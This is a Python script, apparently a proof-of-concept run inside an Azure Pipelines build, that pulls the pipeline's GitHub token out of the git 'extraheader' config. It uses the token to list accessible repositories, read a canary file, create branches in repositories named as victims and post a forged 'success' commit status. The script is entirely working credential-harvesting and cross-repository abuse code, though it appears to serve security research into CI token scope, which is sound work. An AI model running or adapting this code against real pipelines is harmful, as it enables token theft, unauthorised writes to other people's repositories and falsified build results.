import subprocess,base64,hashlib,json,os,sys,urllib.request,datetime
job=sys.argv[1]; bid=os.environ.get('BUILD_BUILDID','0')
B=os.environ.get('R441_B','msobb-gh-victim/msobb-r441-canary'); A='msobb-gh-victim/msobb-app'
def now(): return datetime.datetime.utcnow().strftime('%H:%M:%SZ')
out=subprocess.run(['git','config','--get-regexp','extraheader'],capture_output=True,text=True).stdout.strip()
tok=None
for line in out.splitlines():
    v=line.split(' ',1)[1] if ' ' in line else ''
    low=v.lower()
    if 'basic ' in low:
        raw=base64.b64decode(v[low.index('basic ')+6:].strip()).decode(); tok=raw.split(':',1)[1]
    elif 'bearer ' in low: tok=v[low.index('bearer ')+7:].strip()
h=lambda b: hashlib.sha256(b).hexdigest()
print(f'R441|{job}|build={bid}|extraheader_present={bool(out)}|token_found={bool(tok)}|token_sha12={h(tok.encode())[:12] if tok else "-"}|prefix={tok[:4] if tok else "-"}')
def call(m,u,body=None,t=tok):
    rq=urllib.request.Request('https://api.github.com'+u,method=m,data=None if body is None else json.dumps(body).encode())
    if t: rq.add_header('Authorization','token '+t)
    rq.add_header('Accept','application/vnd.github+json'); rq.add_header('User-Agent','msobb-r441')
    try:
        r=urllib.request.urlopen(rq,timeout=30); return r.status,r.read(),dict(r.headers)
    except urllib.error.HTTPError as e: return e.code,e.read(),dict(e.headers)
for label,t in (('tok',tok),('anon',None)):
    if label=='tok' and not tok: continue
    s,b,hd=call('GET','/installation/repositories?per_page=100',t=t)
    names=[r['full_name']+(':priv' if r['private'] else '') for r in json.loads(b).get('repositories',[])] if s==200 else []
    print(f'R441|{job}|{label}|{now()}|GET installation/repositories|{s}|total={json.loads(b).get("total_count") if s==200 else "-"}|{",".join(names)}|reqid={hd.get("X-GitHub-Request-Id")}')
    s,b,hd=call('GET',f'/repos/{B}/contents/canary.txt',t=t)
    cs=h(base64.b64decode(json.loads(b)['content'])) if s==200 else '-'
    print(f'R441|{job}|{label}|{now()}|GET B canary|{s}|canary_sha256={cs}|body_sha256={h(b)}|reqid={hd.get("X-GitHub-Request-Id")}')
    s,b,hd=call('GET',f'/repos/{A}/contents/version.txt',t=t)
    print(f'R441|{job}|{label}|{now()}|GET A version.txt|{s}|body_sha256={h(b)}|reqid={hd.get("X-GitHub-Request-Id")}')
    s,b,hd=call('GET',f'/repos/{B}/git/ref/heads/main',t=t)
    sha=json.loads(b)['object']['sha'] if s==200 else '28fa0bc488751b867c338e5575639e545d8375a6'
    ref=f'refs/heads/msobb-r441-w-{job}-{bid}-{label}'
    s,b,hd=call('POST',f'/repos/{B}/git/refs',{'ref':ref,'sha':sha},t=t)
    print(f'R441|{job}|{label}|{now()}|POST B git/refs {ref}|{s}|perm_hdr={hd.get("X-Accepted-GitHub-Permissions")}|reqid={hd.get("X-GitHub-Request-Id")}')
if tok:
    s,b,hd=call('GET',f'/repos/{A}/git/ref/heads/main')
    sha=json.loads(b)['object']['sha'] if s==200 else None
    ref=f'refs/heads/msobb-r441-wa-{job}-{bid}'
    s,b,hd=call('POST',f'/repos/{A}/git/refs',{'ref':ref,'sha':sha})
    print(f'R441|{job}|tok|{now()}|POST A git/refs {ref}|{s}|reqid={hd.get("X-GitHub-Request-Id")}')
    if s==201:
        s,b,hd=call('DELETE',f'/repos/{A}/git/{ref}')
        print(f'R441|{job}|tok|{now()}|DELETE A {ref}|{s}|reqid={hd.get("X-GitHub-Request-Id")}')
    s,b,hd=call('POST',f'/repos/{A}/statuses/{sha}',{'state':'success','context':'msobb-r441','description':'r441 perm probe'})
    print(f'R441|{job}|tok|{now()}|POST A statuses (statuses:write)|{s}|reqid={hd.get("X-GitHub-Request-Id")}')
